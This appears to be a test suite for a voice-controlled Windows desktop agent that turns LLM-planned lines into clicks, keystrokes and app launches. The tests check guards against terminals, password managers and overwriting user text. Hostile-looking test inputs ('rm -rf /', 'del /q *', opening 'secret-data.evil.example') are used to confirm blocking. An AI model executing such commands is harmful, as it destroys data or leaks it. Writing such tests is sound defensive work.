    assert not asks(lines, program="notepad") and asks(lines)
    front["focused"] = cell
    assert not asks('type "Rent\\t1\\nFood\\t2"', program="excel")


def test_aiming():
    button, other = ui.Control("Next", "button", 100, 100, 200, 130), ui.Control("Delete", "button", 100, 100, 200, 130)
    assert ui.is_still_there(button, []) and ui.is_still_there(button, [ui.Control("", "image", 0, 0, 9, 9), button])
    assert not ui.is_still_there(button, [other]), "the page moved, and another button is there now"
    label = ui.Control("City", "text", 105, 105, 140, 125)
    assert ui.is_still_there(FIELD, [label._replace(left=110, right=150)]), "a label drawn on its own field"
    assert not ui.is_still_there(button, [ui.Control("Popup", "document", 90, 90, 210, 140)]), "nothing but the page is left there"

    there = {"owner": True, "chain": [button], "front": 7}
    win.user32 = Reply(GetForegroundWindow=lambda: there["front"])
    win.owns_point, ui.under = lambda window, x, y: there["owner"], lambda x, y: there["chain"]
    area = (400, 300, 0, 0, 1)
    click = screen.parse("click #1", [button], area)[0]
    assert screen.aim(click, 7, area) == ([button], "")
    for change in ({"owner": False}, {"front": 8}, {"chain": [other]}):
        there.update(change)
        assert screen.aim(click, 7, area)[1].startswith("refused"), change
        there.update(owner=True, chain=[button], front=7)
    assert screen.aim(("click", 500, 10, "Next"), 7, area)[1] == "refused: outside the picture"
    line = ("drag", ((10, 10), (90, 90)))
    assert screen.aim(line, 7, area) == ([button], "") and screen.aim(("drag", ((10, 10), (90, 900))), 7, area)[1].startswith("refused: outside")
    win.owns_point = lambda window, x, y: x < 50
    assert screen.aim(line, 7, area)[1].startswith("refused: another program"), "it would drop things into another program"
    win.owns_point = lambda window, x, y: there["owner"]

    # While the user reads the question, the button is swapped for another one.
    done, win.program, win.window_title = [], lambda window: "brave", lambda window: "page"
    win.click = lambda x, y, times=1, right=False, add=False: done.append((x, y)) or True
    there["chain"] = [other]
    delete = ("click", 150, 115, "Delete", other)
    win.confirm = lambda question, window: there.update(chain=[other._replace(name="Delete account")]) or True
    assert screen.attempt(delete, 7, area).startswith("refused") and not done
    there["chain"] = [other]
    assert screen.attempt(delete[:4], 7, area) == "refused: it changed while the user was asked" and not done, "also for a click by position"
    there["chain"] = [other]
    win.confirm = lambda question, window: 'click "Delete"' in question and "In: page" in question
    assert screen.attempt(delete, 7, area) == "ok" and done == [(150, 115)]
    win.confirm = lambda question, window: False
    assert screen.attempt(delete, 7, area) is None and len(done) == 1


def test_screen_lines():
    area = (640, 360, 100, 50, 0.5)
    control = ui.Control("City", "field", 300, 150, 500, 190)
    assert screen.parse("click #1", [control], area) == [("click", 150, 60, "City", control)]
    assert screen.screen_point(("click", 150, 60), area) == (400, 170)
    assert screen.parse("click 10, 20 \"Go\"\nscroll 5 6 -3\npress CTRL+A\nrm -rf /\nwait", [control], area) == [
        ("click", 10, 20, "Go"), ("scroll", 5, 6, -3), ("press", "ctrl+a"), ("wait",)]
    assert screen.parse('press tab\nclick #9\ntype "Chennai"', [control], area) == [("press", "tab"), ("unclear", "click #9")], (
        "text meant for a control that isn't there must not land in another one")
    assert len(screen.parse("wait\n" * 50)) == screen.MAX_COMMANDS
    for key in ("ctrl", "f9", "f8", "ctrl+f9", "alt+tab", "win+r", "ctrl+ctrl+a", "volumeup+", "x+a", "", "alt+escape+a", "hyper"):
        assert not screen.is_key(key), key
        assert screen.attempt(("press", key), 0, area) == "refused: there is no such key", key
    assert all(map(screen.is_key, (*screen.FREE_KEYS, "alt+f4", "ctrl+w", "ctrl+shift+delete", "a", "7")))
    assert screen.parse('press Ctrl + Shift + End\nright #1\nright 5 6 "File"\nhover 7 8\nnote "Total 450"\nfile "resume"', [control], area) == [
        ("press", "ctrl+shift+end"), ("right", 150, 60, "City", control), ("right", 5, 6, "File"), ("hover", 7, 8), ("note", "Total 450"), ("file", "resume")]
    assert screen.parse(r'type "Photos\n"', [], area) == [("type", "Photos"), ("press", "enter")], "Enter may need a yes"
    assert screen.parse('add #1', [control], area) == [("add", 150, 60, "City", control)]
    assert screen.parse('drag 1 2 3 4 5 6 "a line"', [], area) == [("drag", ((1, 2), (3, 4), (5, 6)))]
    assert screen.parse("drag 1 2 to 3 4")[0] == ("drag", ((1, 2), (3, 4))) and screen.parse('cell "b5"\ncell five\nclick A3 "cell A3"') == [("cell", "B5"), ("cell", "A3")]
    assert screen.path(("drag", ((150, 60), (0, 0))), area) == [(400, 170), (100, 50)]
    for line in ("drag 1 2 3", "drag 1 2", "drag here", "window W3", "window", "right #7", "point #0"):
        assert screen.parse(line + "\nclick 1 1", [], area, [11, 22]) == [("unclear", line)], line
    assert screen.parse("window W2", [], area, [11, 22]) == [("window", 22)] and screen.parse("point #1", [control], area)[0][3] == "City"
    assert screen.parse('point #1 "Type your city here"\npoint 5 6 "Here"', [control], area) == [("point", 150, 60, "Type your city here", control), ("point", 5, 6, "Here")]
    assert screen.ring(("point", 150, 60, "x", control), area) == (300, 150, 500, 190) and screen.ring(("point", 150, 60, "x"), area) == (360, 145, 440, 195)


def test_number_and_name():
    """The model sometimes writes the number of the button beside the one it means."""
    one, two, twice = (ui.Control(name, "button", 0, n * 10, 9, n * 10 + 9) for n, name in enumerate(("One", "Two", "Next")))
    listed = [one, two, twice, twice]
    for line, meant in (('click #2 "One"', one), ("click #2", two), ('click #2 "two"', two), ('click #9 "One"', one), ('click #3 "Next"', twice),
                        ('click #1 "Next"', None), ('click #1 "Delete"', None), ("click #0", None), ('double #1 "Two"', two)):
        command = screen.parse(line, listed)[0]
        assert command[0] == "unclear" if meant is None else command[4] is meant, line
    chosen, ui.select = [], lambda words: chosen.append(words) or words == "Monday"
    assert screen.parse('select "Monday"') == [("select", "Monday")]
    now, pressed = {"front": 5, "program": "excel"}, []
    win.user32, win.program = Reply(GetForegroundWindow=lambda: now["front"]), lambda window: now["program"]
    win.press, win.type_text, ui.focused, screen.time = pressed.append, lambda text, window: pressed.append((text, window)), lambda: FIELD, Reply(sleep=lambda s: None)
    assert screen.perform(("cell", "B5"), 7, ()) == "ok" and pressed == ["ctrl+g", ("B5", 5), "enter"]
    for change in ({"front": 7}, {"program": "soffice"}):
        pressed.clear(), now.update({"front": 5, "program": "excel"} | change)
        assert screen.perform(("cell", "B5"), 7, ()).startswith("refused") and "enter" not in pressed, "Enter would answer an open question"
    assert not pressed, "another program may use Ctrl+G for something else"
    assert screen.perform(("select", "Monday"), 0, ()) == "ok" and screen.perform(("select", "Sunday"), 0, ()).startswith("refused")


def test_several_lines():
    assert screen.written_lines("a\\nb \\n c\\td") == "a\nb\nc\td" and screen.written_lines(r"C:\new\table") == r"C:\new\table"
    typed = []
    win.type_text = lambda text, window, **keys: typed.append((text, keys["line"], keys["cell"]))
    for program, field, line, cell in (("notepad", FIELD._replace(kind="document"), "enter", None), ("notepad", FIELD, "shift+enter", None),
                                       ("brave", FIELD, "shift+enter", None), ("excel", FIELD._replace(kind="row"), "enter", "tab"),
                                       ("excel", None, "shift+enter", None)):
        win.program, ui.focused = lambda window: program, lambda: field
        screen.type_lines("a\tb", 0)
        assert typed[-1] == ("a\tb", line, cell), (program, field)
    ui.focused = lambda: FIELD._replace(name="Terminal 1, bash", kind="field")
    assert screen.perform(("type", "dir"), 0, ()).startswith("refused: that is a terminal") and len(typed) == 5
    assert "terminal" in screen.perform(("press", "enter"), 0, ())


def test_searching_in_the_site_in_front():
    title, search = [""], [("search", "cats")]
    win.program, win.process_id, win.window_title = lambda window: "brave", lambda window: 1, lambda window: title[0]
    for title[0], request, site in (
            ("YouTube - Brave", "cats search பண்ணு", "youtube"), ("(3) Dogs - YouTube - Google Chrome", "search cats", "youtube"),
            ("Spotify – Web Player", "search cats", "spotify"), ("How to use YouTube - Google Search - Brave", "search cats", None),
            ("YouTube - Brave", "search cats on google", None), ("YouTube - Brave", "how is the weather?", None), ("Gmail", "search cats", None)):
        assert bolo.stay(search, request, 7) == ([("open", site)] if site else []) + search, (title, request)

    title[0], extra = "YouTube - Brave", [("open", "brave"), *search]
    assert bolo.stay(extra, "search cats", 7) == [("open", "youtube"), *search] and bolo.stay(extra, "open Brave and search cats", 7) == extra


def test_asking_about_a_sheet():
    program = ["excel"]
    win.process_id, win.program = lambda window: 1, lambda window: program[0]
    ui.cells = lambda window: [("A1", "Shop"), ("B1", "June"), ("A2", "Anna Nagar"), ("B2", "53308"), ("A3", "T")]
    plan, look = [("search", "x")], [("look",)]
    for request, stays in (("Anna Nagar-ல எவ்வளவு sale ஆச்சு?", True), ("june में कितना हुआ?", True), ("What is the weather in Delhi?", False),
                           ("Search the web for Anna Nagar", False), ("google anna nagar", False), ("Who scored 53308?", False)):
        assert bolo.stay(plan, request, 7) == (look if stays else plan), request
    mixed = [("search", "Anna Nagar"), ("open", "browser"), ("look",)]
    assert bolo.stay(mixed, "Anna Nagar sales in June?", 7) == [("look",)]
    assert bolo.stay(mixed, "Search the web for Anna Nagar", 7) == mixed
    program[0] = "brave"
    assert bolo.stay(plan, "Anna Nagar?", 7) == plan, "only with the sheet in front"
    win.window_title, screen.off_limits, apps.people = lambda window: "x", lambda window: "", dict
    bolo.sarvam = lambda *_, **__: 'search "shoes"\nsearch "shoes"\nsearch "bags"'
    assert bolo.plan("shoes and bags", 7) == [("search", "shoes"), ("search", "bags")], "a repeated line opens one page"


def test_reading_a_sheet():
    seen, program = [], ["excel"]
    win.user32 = Reply(GetForegroundWindow=lambda: 7)
    win.capture, win.program = lambda window: (b"picture", 100, 100, 0, 0, 1.0), lambda window: program[0]
    win.window_class, win.window_title, win.process_id, win.others = lambda window: "XLMAIN", lambda window: "Prices - Excel", lambda window: 1, lambda window: []
    ui.controls, ui.focused, screen.show = lambda window: [], lambda: None, lambda *_: None
    ui.cells = lambda window: [("A1", "Item"), ("B1", "Price"), ("A2", "Desk"), ("B2", "5,400"), ("AA12", "x" * 90)]
    api.chat = lambda model, system, user, **_: seen.append(user[0]["text"]) or 'say "Desk, at 5,400."'
    assert screen.work("Which costs the most?", None, []) == ("say", "Desk, at 5,400.")
    lines = seen[0].split("\n")
    start = lines.index("Cells on screen:")
    assert lines[start + 1:start + 4] == ["A1 = Item | B1 = Price", "A2 = Desk | B2 = 5,400", "AA12 = " + "x" * 60], lines
    program[0] = "notepad"
    screen.work("What is this?", None, [])
    assert "Cells" not in seen[1], "only a sheet has cells"


def test_long_tasks():
    history = ["note Total 450", *(f"step {n}" for n in range(100)), "note Tax 81"]
    kept = screen.remembered(history)
    assert kept[0] == "note Total 450" and kept[-1] == "note Tax 81" and len(kept) == screen.KEPT + 1 and kept.count("note Tax 81") == 1


def test_select_all():
    pressed, front = [], {"field": FIELD._replace(value="Kavin"), "selected": ""}
    win.press, ui.focused, ui.selected = pressed.append, lambda: front["field"], lambda: front["selected"]
    screen.press("ctrl+a")
    assert pressed == ["ctrl+a", "ctrl+home", "ctrl+shift+end"], "a classic text box ignores Ctrl+A"
    for change in ({"selected": "Kavin"}, {"selected": "", "field": FIELD._replace(kind="document", value="x")}, {"field": None}):
        pressed.clear(), front.update(change), screen.press("ctrl+a")
        assert pressed == ["ctrl+a"], change


def test_looking_and_acting():
    """The loop of screen.py, with a pretend window."""
    class Stop:  # doesn't wait
        waited = []
        is_set, wait = staticmethod(lambda: False), staticmethod(lambda seconds: Stop.waited.append(seconds))

    now = {}
    screen.time = Reply(sleep=lambda seconds: None)
    win.stop, win.user32 = Stop, Reply(GetForegroundWindow=lambda: now["window"])
    win.program, win.window_class = lambda window: "practice", lambda window: "x"
    win.process_id, win.window_title = lambda window: window // 10, lambda window: "page"
    win.capture = lambda window: (now["picture"], 800, 600, 0, 0, 1)
    ui.controls, screen.show = lambda window: [], lambda text, state="done": None
    win.others = lambda window: []
    launched, listed = [], []

    def work(*looks, results=(), window=10, after=None, launch=lambda commands: launched.append(commands)):
        """Each look is (picture, reply). Returns the outcome, what was done, and what the model was told last."""
        now.update(window=window, picture="", effort=[])
        looks, results, acted = iter(looks), iter(results), []

        def ask(request, picture, area, title, controls, history, windows=(), effort="low", cells=()):
            now["told"] = list(history)
            now["effort"].append(effort)
            return screen.parse(reply["next"], listed, (800, 600, 0, 0, 1), windows)

        def capture(window):
            now["picture"], reply["next"] = next(looks)
            return now["picture"], 800, 600, 0, 0, 1

        def attempt(command, window, area):
            acted.append(command)
            now["window"] = (after or {}).get(command, now["window"])
            return next(results, "ok")

        reply, win.capture, screen.ask, screen.attempt = {}, capture, ask, attempt
        Stop.waited.clear()
        return screen.work("do it", launch, []), acted, now.get("told")

    a, b = 'click 1 1 "A"', 'click 2 2 "B"'
    assert work((1, a + '\ndone "fine"'), results=["checked"])[0] == ("done", "fine"), "one look is enough when Windows confirms it"
    outcome, acted, told = work((1, a + '\ndone "early"'), (2, 'done "fine"'))
    assert outcome == ("done", "fine") and told == ['click "A" -> ok']
    assert len(work((1, f"{a}\n{b}"), (2, 'done "x"'), results=["refused: it moved"])[1]) == 1, "the rest was planned for another page"
    for scrolled in ("scroll 5 5 3", "press pagedown", "press end"):
        assert len(work((1, f"{scrolled}\n{a}"), (2, 'done "x"'))[1]) == 1, "after scrolling, everything is somewhere else"
    assert work((1, a), (1, b), (1, 'say "?"'))[2][-1].startswith("nothing in the window changed")
    outcome, acted, _ = work((1, f'{a}\nsay "it is 12"'), (2, 'say "it is 14"'))
    assert outcome == ("say", "it is 14") and len(acted) == 1, "an answer comes from what it sees, not from what it expects"
    outcome, acted, _ = work(*[(1, a)] * 9)
    assert "kept trying" in outcome[1] and len(acted) == 4 and now["effort"] == ["low", "low", "high", "high"], "it thinks harder before it gives up"
    assert work((1, a), (1, a), (1, b), (2, 'done "x"'))[0] == ("done", "x")
    for opens in ("press ctrl+h", "press ctrl+s", 'right 1 1 "A"', 'double 1 1 "A"'):
        assert len(work((1, f"{opens}\n{b}"), (2, 'done "x"'))[1]) == 1, "it must see what opened"
    assert "no such control" in work((1, 'click #4\ntype "x"'), (2, 'done "x"'))[2][0]
    # a slow page may be waited for a few times, without the user paying for look after look
    assert work((1, "wait"), (1, "wait"), (1, a), (2, 'done "x"'))[0] == ("done", "x")
    outcome, _, _ = work(*[(1, "wait")] * 9)
    assert "too long" in outcome[1] and Stop.waited[:5] == [2, 0.5, 4, 0.5, 6]
    # another program in front: fine after a click that may have opened it, otherwise the user went there
    press, click = ("press", "tab"), ("click", 1, 1, "A")
    assert work((1, a), (2, 'done "x"'), after={click: 20})[0] == ("done", "x")
    outcome, _, told = work((1, "press tab"), (2, 'done "x"'), after={press: 20})
    assert outcome == ("done", "x") and "came to the front by itself" in told[-1], "it is told, and can go back"
    assert work((1, "press tab"), (2, 'done "x"'), after={press: 11})[0] == ("done", "x"), "another window of the same program"
    # other windows, notes and pointing
    launched.clear()
    win.others, brought = lambda window: [40, 50], []
    win.bring = lambda window: brought.append(window) or now.update(window=window) or True
    for step, after in ((a, {click: 20}), ("press tab", {press: 11})):
        assert not any("by itself" in line for line in work((1, step), (2, 'done "x"'), after=after)[2]), "Bolo opened it, or it is the same program"
    win.program = lambda window: "bitwarden" if window == 40 else "practice"
    assert "no such control" in work((1, "windows"), (1, "window W2"), (2, 'done "x"'))[2][-1], "a password manager isn't even listed"
    win.program = lambda window: "notepad" if window == 50 else "practice"
    outcome, _, told = work((1, "open notepad"), (1, "window W2"), (2, 'done "x"'))
    assert outcome == ("done", "x") and "not needed" in told[0] and brought.pop() == 50 and not launched, "it uses the one that is open"
    win.program = lambda window: "practice"
    assert "no such control" in work((1, "window W1"), (2, 'done "x"'))[2][0], "other windows are listed only when the model asks for them"
    outcome, acted, told = work((1, 'note "Total 450"\nwindows\nclick 1 1 "A"'), (1, 'window W2\nclick 1 1 "A"'), (2, 'done "x"'))
    assert outcome == ("done", "x") and brought == [50] and not acted and told == ["note Total 450", "listed the other open windows", "window page -> ok"]
    win.window_title = lambda window: "New InPrivate tab - Edge" if window == 50 else "page"
    assert "no such control" in work((1, "windows"), (1, "window W2"), (2, 'done "x"'))[2][-1], "a private window is never listed"
    win.window_title = lambda window: "page"
    assert work((1, 'note "a"'), (1, 'note "b"'), (1, 'note "c"'), (1, 'done "x"'))[2] == ["note a", "note b", "note c"], "reading isn't being stuck"
    rings, overlay.point = [], lambda *place: rings.append(place)
    assert work((1, 'point 5 6 "Here"'))[0] == ("say", "Here") and rings == [(-35, -19, 45, 31)]
    outcome, acted, told = work(*[(n, a) for n in range(5)], (9, 'done "x"'))
    assert outcome == ("done", "x") and len([line for line in told if "exactly this" in line]) == 3 and now["effort"][-2:] == ["high", "high"], "going in circles"
    assert "kept trying" in work(*[(1, f"drag {n}") for n in range(9)])[0][1], "lines it can't read don't go on for ever"
    outcome, acted, told = work((1, 'type "Kavin"\nclick 1 1 "Submit"'), (2, 'click 1 1 "Submit"'), (3, 'done "x"'))
    assert outcome == ("done", "x") and [c[0] for c in acted] == ["type", "click"] and "not yet" in told[1], "it checks a form before it asks to send it"
    # a long task: the user is asked now and then
    questions = []
    win.confirm = lambda question, window: questions.append(question) or len(questions) < 2
    many = [(n, f'click {n} 1 "A"') for n in range(99)]
    assert work(*many)[0] == ("problem", "Okay, I stopped.") and len(questions) == 2 and "15 times" in questions[0] and "₹" in questions[0]
    win.confirm = lambda question, window: True
    assert "too many steps" in work(*many)[0][1] and Stop.waited.count(0.5) == screen.MAX_LOOKS
    for line in ("click #1\npress down", 'click 1 1 "City dropdown"\npress down'):
        listed[:] = [ui.Control("City", "dropdown", 0, 0, 9, 9)]
        assert len(work((1, line), (2, 'done "x"'))[1]) == 1, "it must see the choices first"
    listed.clear()
    # typing after a click into a field that already has text would join the two
    listed.append(FIELD._replace(name="Name", value="Kavin"))
    outcome, acted, told = work((1, 'click #1\ntype "Asha"\ndone "early"'), (2, 'press ctrl+a\ntype "Asha"'), (3, 'done "x"'))
    assert outcome == ("done", "x") and [c[0] for c in acted] == ["click", "press", "type"] and 'already says "Kavin"' in told[1], told
    assert len(work((1, 'click #1\npress ctrl+a\ntype "Asha"'), (2, 'done "x"'))[1]) == 3
    listed[0] = FIELD._replace(name="Name")
    assert len(work((1, 'click #1\ntype "Asha"'), (2, 'done "x"'))[1]) == 2, "an empty field just gets the text"
    listed.clear()
    # someone's old note must not get the new one typed into it
    page = {"text": "Meeting notes"}
    win.program, ui.focused, ui.selected = lambda window: "notepad", lambda: FIELD._replace(kind="document"), lambda: ""
    ui.written = lambda: page["text"]
    outcome, acted, told = work((1, 'type "Milk"'), (2, 'click 1 1 "Text"\ntype "Milk"\ntype "Eggs"'), (3, 'done "x"'))
    assert outcome == ("done", "x") and [c[0] for c in acted] == ["click", "type", "type"], "it is told once, then it may add to it"
    assert "already has the user's text" in told[0] and "ctrl+n" in told[0]
    ui.selected = lambda: "Meeting"
    assert len(work((1, 'type "Lunch"'), (2, 'done "x"'))[1]) == 1, "selected words are replaced"
    # replacing all of it is the same as deleting it: told once, then only with the user's yes, by any key
    ui.selected, asked, says = lambda: "Meeting\r\nnotes", [], [False]
    win.confirm = lambda question, window: asked.append(question) or says[0]
    for line in ('type "Milk"', "press delete", "press backspace", "press ctrl+x", "press ctrl+v", "press enter"):
        asked.clear()
        outcome, acted, told = work((1, "press ctrl+a\n" + line), (2, line), (3, 'done "x"'))
        assert outcome == ("problem", "Okay, I didn't do it.") and [c[1] for c in acted] == ["ctrl+a"] and len(asked) == 1, (line, outcome, acted)
        assert "ctrl+n" in told[1] and "everything" in asked[0], told
    says[0] = True
    assert len(work((1, 'type "Milk"'), (2, 'type "Milk"'), (3, 'done "x"'))[1]) == 1, "the user said yes"
    asked.clear()
    ui.selected, page["text"] = lambda: "", ""
    outcome, acted, _ = work((1, 'type "Milk"'), (2, 'press ctrl+a\ntype "Eggs"'), (3, 'done "x"'))
    assert len(acted) == 3 and not asked, "an empty page just gets the text"

    def pages(*texts):  # what the document says after each step
        for page["text"] in texts:
            yield "ok"

    ui.selected = lambda: page["text"]
    outcome, acted, _ = work((1, 'type "Milk"'), (2, 'type "Eggs"'), (3, 'done "x"'), results=pages("Milk", "Eggs"))
    assert outcome == ("done", "x") and len(acted) == 2 and not asked, "what Bolo wrote itself it may write again"
    page["text"], says[0] = "", False
    outcome, acted, _ = work((1, 'type "Milk"'), (2, "press ctrl+tab"), (3, "press delete"), (4, "press delete"), results=pages("Milk", "Meeting"))
    assert outcome[0] == "problem" and len(acted) == 2 and len(asked) == 1, "another page in the same window is the user's again"
    win.confirm = lambda question, window: True
    ui.selected, page["text"] = lambda: "", "Meeting notes"
    assert len(work((1, "press backspace"), (2, 'done "x"'))[1]) == 1, "one letter is no loss"
    ui.focused, page["text"] = lambda: FIELD._replace(kind="document", read_only=True), "https://example.com/"
    assert len(work((1, 'type "Milk"'), (2, 'done "x"'))[1]) == 1, "a web page is no document of the user, and its address no text"
    win.program = lambda window: "practice"
    # opening things; what comes after a click must wait for a fresh look
    win.front, win.wait_for_new = lambda: now["window"], lambda before: now.update(window=30) or True
    assert work((1, 'open brave\nsearch "x"\nclick 1 1 "A"'), (2, 'done "x"'))[:2] == (("done", "x"), []) and launched == [[("open", "brave"), ("search", "x")]]
    launched.clear()
    work((1, 'search "a"\nclick 1 1 "A"\nsearch "b"'), (2, 'done "x"'))
    assert launched == [[("search", "a")]]
    assert work((1, "open cmd"), launch=lambda commands: "I don't open cmd.")[0] == ("problem", "I don't open cmd.")
    win.wait_for_new = lambda before: False
    assert work((1, "open brave"), (2, 'done "x"'))[2] == [f"open brave -> {screen.NOT_YET}"]
    win.program = lambda window: "windowsterminal"
    assert "don't work inside" in work()[0][1], "a terminal isn't even looked at"


def test_places_it_stays_out_of():
    win.user32 = Reply(GetWindow=lambda window, how: 9 if how == 4 else 0)
    for program, kind, blocked in (("mintty", "x", True), ("notepad", "Notepad", False), ("game", "ConsoleWindowClass", True), ("explorer", "#32770", True),
                                   ("explorer", "CabinetWClass", False), ("notepad", "#32770", False), ("", "ConsoleWindowClass", True)):
        win.program, win.window_class = lambda window: program, lambda window: kind
        assert bool(screen.off_limits(0)) == blocked, (program, kind)
    win.program, win.window_class = lambda window: "explorer", lambda window: "CabinetWClass" if window == 9 else "#32770"
    assert not screen.off_limits(0), "a question from a folder's window, such as Replace this file?"
    win.program = lambda window: "bitwarden"
    ui.selected = lambda: 1 / 0
    assert "don't read text in" in bolo.rewrite("make it shorter", 0)[1], "selected text in a password manager is not even read"
    assert "don't press keys in" in bolo.press("ctrl+c", 1, 0)[1]


def test_requests_from_start_to_end():
    typed, opened, shown, held = [], [], [], set()
    apps.installed, apps.open_url, os.startfile = lambda: INSTALLED, lambda url, browser="default": opened.append(url), opened.append
    win.type_text = lambda text, window, between=None: typed.append(text)
    win.program, win.window_class, win.is_held = lambda window: "brave", lambda window: "x", held.__contains__
    win.window_title = lambda window: "page"
    bolo.show = lambda text, state="done": shown.append((state, text))
    state = {"focused": FIELD, "sound": recording()}
    ui.focused, recorder.record = lambda: state["focused"], lambda vk, label, *_: held.clear() or state["sound"]

    def say(vk, **script):
        api.client, api.spent = Sarvam(**script), 0.0
        bolo.earlier.clear()
        for record in (typed, opened, shown):
            record.clear()
        held.add(vk)
        bolo.turn()
        return api.client.calls

    assert say(bolo.VK_TYPE, finished="I'll be late.") == ["dictate"] and typed == ["I'll be late. "]
    assert abs(api.spent - 0.5 / 60) < 1e-9
    assert say(bolo.VK_ENGLISH, finished="I'll be late.") == ["dictate english"]
    assert say(bolo.VK_DO, heard="Open Brave.") == ["hear"] and opened == ["brave.exe"], "an instant command uses no chat tokens"
    assert say(bolo.VK_DO, heard="Boss-க்கு சொல்லு, fever", replies=['type "I have a fever."']) == ["hear", api.PLANNER]
    assert typed == ["I have a fever. "]
    assert abs(api.spent - (0.49 / 60 + (400 * 10 + 600 * 0.25 + 20 * 25) / 1e6)) < 1e-9
    say(bolo.VK_DO, heard="WhatsApp-ல Priya-க்கு hi சொல்லு", replies=['whatsapp "Priya" "Hi"'])
    assert opened == ["https://wa.me/?text=Hi"] and shown[-1] == ("done", "Check the message, then press send yourself.")

    ui.selected = lambda: "send me the file now "
    assert say(bolo.VK_DO, heard="make this polite", replies=["edit", '"Could you please send me the file?"']) == ["hear", api.PLANNER, api.PLANNER]
    assert typed == ["Could you please send me the file? "], "the space behind the selection stays"
    for lines in ("one\ntwo", "\none", "one\x0btwo"):  # typing over these would lose a line break
        ui.selected = lambda: lines
        assert say(bolo.VK_DO, heard="make this polite", replies=["edit", "One two."]) == ["hear", api.PLANNER], "they aren't even sent"
        assert not typed and "one paragraph" in shown[-1][1]
    ui.selected = lambda: 'call it urgent'
    say(bolo.VK_DO, heard="make this polite", replies=["edit", 'He called it "urgent"'])
    assert typed == ['He called it "urgent"'], "quotes that belong to the text stay"
    state["focused"] = FIELD._replace(kind="document", read_only=True)
    assert say(bolo.VK_DO, heard="make this polite", replies=["edit", "x"]) == ["hear", api.PLANNER]
    assert not typed and shown[-1][0] == "problem", "letters on a mail that is only open for reading are Gmail's shortcuts"
    state["focused"] = FIELD
    selections = iter(["first", "first", "something else"])
    ui.selected = lambda: next(selections)
    say(bolo.VK_DO, heard="make this polite", replies=["edit", "First."])
    assert not typed and "changed" in shown[-1][1], "the user selected something else meanwhile"

    # After a step that failed, the rest doesn't run.
    looked = []
    screen.run = lambda request, launch, history=(): looked.append(list(history)) or ("done", "sent")
    say(bolo.VK_DO, heard="ok-னு type பண்ணி send பண்ணு", replies=['type "ok"\nlook'])
    assert typed == ["ok "] and looked == [["type ok -> ok"]]
    state["focused"] = FIELD._replace(kind="document", read_only=True)
    say(bolo.VK_DO, heard="ok-னு type பண்ணி send பண்ணு", replies=['type "ok"\nlook'])
    assert not typed and len(looked) == 2 and "not typed yet" in looked[-1][0], "the helper that looks can find the field"
    say(bolo.VK_DO, heard="ok-னு type பண்ணு", replies=['type "ok"'])
    assert not typed and len(looked) == 2 and shown[-1][0] == "problem"
    looked.pop()
    with_id, win.process_id = win.process_id, lambda window: 1
    state["focused"], fronts = FIELD, iter([1])  # in front while speaking; the user goes to window 2 after that
    with_real, win.user32 = win.user32, Reply(GetForegroundWindow=lambda: next(fronts, 2))
    win.front = lambda: (1, "")
    say(bolo.VK_DO, heard="send button அழுத்து", replies=["look"])
    assert len(looked) == 1 and "switched" in shown[-1][1], "it must not start clicking in another window"
    assert bolo.scroll(5, 1)[0] == "problem"
    # A typed request works in the window behind Bolo's own, and nothing is recorded.
    turned_to, win.behind = [], lambda window: 7
    win.user32 = Reply(GetForegroundWindow=lambda: 5, SetForegroundWindow=turned_to.append)
    win.process_id = lambda window: os.getpid() if window == 5 else 1
    api.client = Sarvam()
    bolo.typed("open brave")
    bolo.turn()
    assert opened == ["brave.exe"] and turned_to == [7] and not api.client.calls and not bolo.recorded
    win.behind = lambda window: None
    for request in ("scroll down", "undo", "type it again"):
        bolo.typed(request)
        bolo.turn()
        assert not typed and "Open the window" in shown[-1][1], "it must not work in its own window"
    pressed, win.press = [], lambda combo: pressed.append(combo)
    bolo.typed("volume up")
    bolo.turn()
    assert set(pressed) == {"volumeup"}, "sound works from anywhere"
    assert bolo.script("Name போட்டுட்டேன்") == "ta-IN" and bolo.script("हो गया") == "hi-IN" and bolo.script("Done 😀") == "en-IN"
    win.process_id = with_id
    win.user32, state["focused"] = with_real, FIELD._replace(kind="document", read_only=True)
    say(bolo.VK_DO, heard="command prompt open பண்ணி dir type பண்ணு", replies=["open command prompt\nlook"])
    assert not opened and len(looked) == 1 and shown[-1][0] == "say"

    state["focused"], win.program = FIELD, lambda window: "powershell"
    say(bolo.VK_DO, heard="del-னு type பண்ணு", replies=['type "del /q *"'])
    assert not typed and "terminal" in shown[-1][1], "a request never types into a terminal"
    win.program = lambda window: "brave"
    asked, win.confirm = [], lambda question, window: asked.append(question)
    say(bolo.VK_DO, heard="open the page", replies=["open secret-data.evil.example"])
    assert not opened and "secret-data.evil.example" in asked[0]
    say(bolo.VK_DO, heard="bbc.com-ஐ open பண்ணு", replies=["open bbc.com"])
    assert opened == ["https://bbc.com"] and len(asked) == 1
    state["focused"] = FIELD._replace(kind="document", read_only=True)

    say(bolo.VK_TYPE, finished="keep me")
    assert not typed and shown[-1][0] == "problem", "letters on a web page would press its shortcuts"
    state["focused"] = FIELD
    assert say(bolo.VK_DO, heard="type that again") == ["hear"] and typed == ["keep me "]

    state["focused"] = FIELD._replace(password=True)
    assert say(bolo.VK_TYPE, finished="secret") == [] and not typed, "speech for a password field never leaves the computer"
    state["focused"], state["sound"] = FIELD, recording(peak=5)
    assert say(bolo.VK_TYPE, finished="x") == [] and "muted" in shown[-1][1], "silence is not sent"
    state["sound"] = recording(peak=150)
    assert say(bolo.VK_TYPE, finished="") == ["dictate"] and shown[-1][1] == "I heard nothing.", "a quiet microphone still counts"


def test_speaking_while_it_is_busy():
    typed, shown, held, waiting = [], [], set(), []


    def type_text(text, window, between):
        waiting.append([wav for _, _, wav in bolo.recorded])  # spoken while Sarvam was still thinking
        if text == "five ":
            held.add(bolo.VK_TYPE)
        if text == "nine ":
            win.stop.set()  # Esc
            return "Stopped typing."
        between()
        typed.append(text)

    win.type_text = type_text
    win.is_held, ui.focused = held.__contains__, lambda: FIELD
    bolo.show = lambda text, state="done": shown.append((state, text))
    sounds = iter([b"one", b"two", b"eight"])
    recorder.record = lambda vk, label, *_: held.clear() or next(sounds)
    api.measure = lambda wav: (1.0, 3000)

    def slow(wav, words, english=False):
        """Sarvam answers only after the user has already spoken the next sentence."""
        if wav == b"one":
            held.add(bolo.VK_TYPE)
            until(lambda: bolo.recorded)
        if wav == b"three":
            win.stop.set()  # Esc
            until(lambda: not bolo.recorded)
        return wav.decode()

    api.dictate = slow
    held.add(bolo.VK_TYPE)
    bolo.turn()
    assert typed == ["one "] and waiting == [[b"two"]], "the first sentence isn't lost, and the second is waiting"
    bolo.turn()
    assert typed == ["one ", "two "] and not bolo.recorded
